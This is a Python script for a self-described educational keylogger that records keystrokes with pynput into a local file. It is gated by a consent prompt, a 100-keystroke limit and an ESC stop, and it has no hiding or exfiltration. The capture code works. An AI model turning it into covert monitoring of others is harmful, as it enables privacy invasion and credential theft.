import os
import sys
from datetime import datetime
from pynput import keyboard

class EducationalKeylogger:
    def __init__(self, log_file="keylog_educational.txt"):
        """Initialize with user consent verification"""
        self.log_file = log_file
        self.keystrokes = []
        self.max_keystrokes = 100  # Safety limit for demo
        
        # Critical: Verify ethical use
        if not self.verify_ethical_use():
            print("Ethical use verification failed. Exiting.")
            sys.exit(1)
            
        print(f"Educational logger started. Logging to: {log_file}")
        print("This will stop automatically after 100 keystrokes for demonstration.")
    
    def verify_ethical_use(self):
        """Ensure user understands ethical implications"""
        print("\n" + "="*60)
        print("ETHICAL USE VERIFICATION REQUIRED")
        print("="*60)
        print("This is for EDUCATIONAL PURPOSES ONLY.")
        print("\nLegal uses include:")
        print("- Monitoring YOUR OWN devices")
        print("- Parental monitoring of MINOR children's devices")
        print("- Corporate monitoring WITH employee consent")
        print("- Security research with EXPLICIT authorization")
        print("\nILLEGAL uses include:")
        print("- Monitoring others without consent")
        print("- Installing on public/school/work computers without authorization")
        print("- Any use that violates privacy laws")
        print("- " + "="*60)
        
        consent = input("\nDo you understand and agree to use this ethically? (yes/no): ")
        if consent.lower() != 'yes':
            return False
            
        purpose = input("Describe your legitimate use case: ")
        print(f"\nUse case noted: {purpose}")
        print("Starting in 5 seconds... Press ESC to exit anytime.")
        
        return True
    
    def on_press(self, key):
        """Capture key presses with safety limits"""
        try:
            # Limit for safety in demonstration
            if len(self.keystrokes) >= self.max_keystrokes:
                print(f"\nReached {self.max_keystrokes} keystroke limit for demo. Stopping.")
                return False
            
            # Record the key
            key_str = str(key).replace("'", "")
            
            # Handle special keys
            if hasattr(key, 'char') and key.char:
                key_str = key.char
            elif key == keyboard.Key.space:
                key_str = " "
            elif key == keyboard.Key.enter:
                key_str = "\n"
            elif key == keyboard.Key.tab:
                key_str = "[TAB]"
            elif key == keyboard.Key.esc:
                print("\nESC pressed. Stopping logger.")
                return False
            
            self.keystrokes.append(key_str)
            
            # Save periodically
            if len(self.keystrokes) % 10 == 0:
                self.save_to_file()
                
        except Exception as e:
            print(f"Error: {e}")
            
        return True
    
    def save_to_file(self):
        """Save captured keystrokes to file"""
        try:
            timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            with open(self.log_file, "a", encoding="utf-8") as f:
                f.write(f"\n\n--- Session: {timestamp} ---\n")
                f.write(''.join(self.keystrokes[-10:]))  # Only last 10 for demo
        except Exception as e:
            print(f"Save error: {e}")
    
    def run(self):
        """Start the keylogger with keyboard listener"""
        print(f"\nLogging started. Press ESC to stop.")
        
        with keyboard.Listener(on_press=self.on_press) as listener:
            listener.join()
        
        # Final save
        self.final_save()
        print(f"\nDemo complete. Check {self.log_file}")
    
    def final_save(self):
        """Save all keystrokes at the end"""
        try:
            timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            with open(self.log_file, "a", encoding="utf-8") as f:
                f.write(f"\n\n=== FINAL LOG - {timestamp} ===\n")
                f.write(f"Total keystrokes captured: {len(self.keystrokes)}\n")
                f.write("Content:\n")
                f.write(''.join(self.keystrokes))
        except Exception as e:
            print(f"Final save error: {e}")

# Installation requirements note
print("\n" + "="*60)
print("INSTALLATION NOTE:")
print("You need to install: pip install pynput")
print("="*60)

if __name__ == "__main__":
    # Only run if user explicitly executes
    if input("\nType 'RUN' to execute (or anything else to cancel): ") == 'RUN':
        logger = EducationalKeylogger()
        logger.run()
    else:
        print("Execution cancelled.")